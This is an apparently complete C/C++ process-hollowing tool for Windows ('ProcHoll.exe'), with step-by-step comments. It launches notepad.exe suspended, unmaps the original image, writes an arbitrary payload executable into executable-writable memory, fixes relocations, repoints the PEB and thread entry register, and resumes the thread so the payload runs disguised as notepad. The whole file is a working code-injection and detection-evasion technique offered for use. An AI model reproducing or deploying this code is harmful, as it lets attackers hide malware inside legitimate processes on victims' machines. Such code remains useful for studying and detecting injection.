#include <stdio.h>
#include <windows.h>
#include <winternl.h>
#include <iostream>
#include "Header.h"

int main(int argc, char* argv[]) {

    if (argc != 2) {
        printf("Usage: ProcHoll.exe <payload.exe>\n");
        return 0;
    }

    // Create notepad.exe in a suspended state so its memory can be
    // modified before the main thread begins executing
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = {};

    CreateProcessA(
        "C:\\Windows\\System32\\notepad.exe",
        NULL, NULL, NULL, FALSE,
        CREATE_SUSPENDED,
        NULL, NULL,
        &si, &pi
    );

    // Retrieve the suspended thread's CPU register state.
    // We need this to locate the PEB and later redirect the entry point.
    CONTEXT ctx = {};
    ctx.ContextFlags = CONTEXT_FULL;
    GetThreadContext(pi.hThread, &ctx);

    // Read the image base address from the PEB.
    // On x64: RDX holds the PEB address, ImageBase is at PEB + 0x10.
    // On x86: EBX holds the PEB address, ImageBase is at PEB + 0x8.
    PVOID baseAddress = NULL;

#ifdef _WIN64
    ReadProcessMemory(pi.hProcess,
        (PBYTE)ctx.Rdx + 0x10,
        &baseAddress, sizeof(PVOID), NULL);
#else
    ReadProcessMemory(pi.hProcess,
        (PBYTE)ctx.Ebx + 0x8,
        &baseAddress, sizeof(PVOID), NULL);
#endif

    // Resolve NtUnmapViewOfSection at runtime from ntdll.
    // This removes the original notepad image from the process address space.
    auto NtUnmapViewOfSection =
        (_NtUnmapViewOfSectionFunc)GetProcAddress(
            GetModuleHandleA("ntdll"), "NtUnmapViewOfSection");

    NtUnmapViewOfSection(pi.hProcess, baseAddress);

    // Open the payload PE file and read it into a local buffer
    HANDLE file = CreateFileA(argv[1], GENERIC_READ, 0, NULL,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

    DWORD size = GetFileSize(file, NULL);
    char* PEBytes = (char*)malloc(size);

    DWORD read;
    ReadFile(file, PEBytes, size, &read, NULL);
    CloseHandle(file);

    // Parse the DOS and NT headers to extract image metadata
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)PEBytes;
    PIMAGE_NT_HEADERS nt  = (PIMAGE_NT_HEADERS)(PEBytes + dos->e_lfanew);

    // Allocate memory inside the target process at the same base address.
    // If ASLR places it elsewhere, baseOffset will be non-zero and
    // relocations will be needed.
    PVOID alloc = VirtualAllocEx(pi.hProcess, baseAddress,
        nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    // Calculate the delta between where the PE expects to be loaded
    // and where it was actually allocated
#ifdef _WIN64
    DWORD64 baseOffset = (DWORD64)alloc - nt->OptionalHeader.ImageBase;
    nt->OptionalHeader.ImageBase = (DWORD64)alloc;
#else
    DWORD baseOffset = (DWORD)alloc - nt->OptionalHeader.ImageBase;
    nt->OptionalHeader.ImageBase = (DWORD)alloc;
#endif

    // Write the PE headers into the target process
    WriteProcessMemory(pi.hProcess, alloc, PEBytes,
        nt->OptionalHeader.SizeOfHeaders, NULL);

    // Write each section from the file into its correct virtual address
    PIMAGE_SECTION_HEADER sec =
        (PIMAGE_SECTION_HEADER)(PEBytes + dos->e_lfanew + sizeof(IMAGE_NT_HEADERS));

    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        WriteProcessMemory(pi.hProcess,
            (PBYTE)alloc + sec[i].VirtualAddress,
            PEBytes + sec[i].PointerToRawData,
            sec[i].SizeOfRawData, NULL);
    }

    // Relocations are only needed when the image landed at a different base
    if (baseOffset) {

        // Find the raw file offset of the .reloc section
        DWORD relocAddress = 0;
        for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
            if (memcmp(sec[i].Name, ".reloc", 6) == 0) {
                relocAddress = sec[i].PointerToRawData;
                break;
            }
        }

        IMAGE_DATA_DIRECTORY relocData =
            nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];

        DWORD offset = 0;

        // Walk every relocation block in the .reloc section
        while (offset < relocData.Size) {

            // Each block header describes one 4KB page
            PRELOCATION_BLOCK block =
                (PRELOCATION_BLOCK)(PEBytes + relocAddress + offset);
            offset += sizeof(RELOCATION_BLOCK);

            // Entries follow immediately after the block header
            PRELOCATION_ENTRY entries =
                (PRELOCATION_ENTRY)(PEBytes + relocAddress + offset);

            DWORD count =
                (block->BlockSize - sizeof(RELOCATION_BLOCK)) /
                sizeof(RELOCATION_ENTRY);

            for (int i = 0; i < (int)count; i++) {

                // Type 0 is a padding entry — nothing to patch
                if (entries[i].Type == 0) continue;

                // Absolute address inside the target process that needs fixing
                DWORD field = block->PageAddress + entries[i].Offset;

#ifdef _WIN64
                // Read the original pointer, apply the base delta, write it back
                DWORD64 value = 0;
                ReadProcessMemory(pi.hProcess,
                    (PBYTE)alloc + field, &value, sizeof(PVOID), NULL);
                value += baseOffset;
                WriteProcessMemory(pi.hProcess,
                    (PBYTE)alloc + field, &value, sizeof(PVOID), NULL);
#else
                DWORD value = 0;
                ReadProcessMemory(pi.hProcess,
                    (PBYTE)alloc + field, &value, sizeof(PVOID), NULL);
                value += baseOffset;
                WriteProcessMemory(pi.hProcess,
                    (PBYTE)alloc + field, &value, sizeof(PVOID), NULL);
#endif
            }

            // Advance past all entries to the next block
            offset += count * sizeof(RELOCATION_ENTRY);
        }
    }

    // Update the PEB's ImageBase to reflect the new location,
    // then set the thread's entry point register to the payload's entry point
#ifdef _WIN64
    WriteProcessMemory(pi.hProcess,
        (PBYTE)ctx.Rdx + 0x10,
        &nt->OptionalHeader.ImageBase, sizeof(PVOID), NULL);
    ctx.Rcx = (DWORD64)((PBYTE)alloc + nt->OptionalHeader.AddressOfEntryPoint);
#else
    WriteProcessMemory(pi.hProcess,
        (PBYTE)ctx.Ebx + 0x8,
        &nt->OptionalHeader.ImageBase, sizeof(PVOID), NULL);
    ctx.Eax = (DWORD)((PBYTE)alloc + nt->OptionalHeader.AddressOfEntryPoint);
#endif

    // Apply the modified context and let the thread run
    SetThreadContext(pi.hThread, &ctx);
    printf("[*] Press ENTER to resume...\n");
    getchar();
    ResumeThread(pi.hThread);

    printf("[+] Hollowing complete\n");
    free(PEBytes);
    return 0;
}
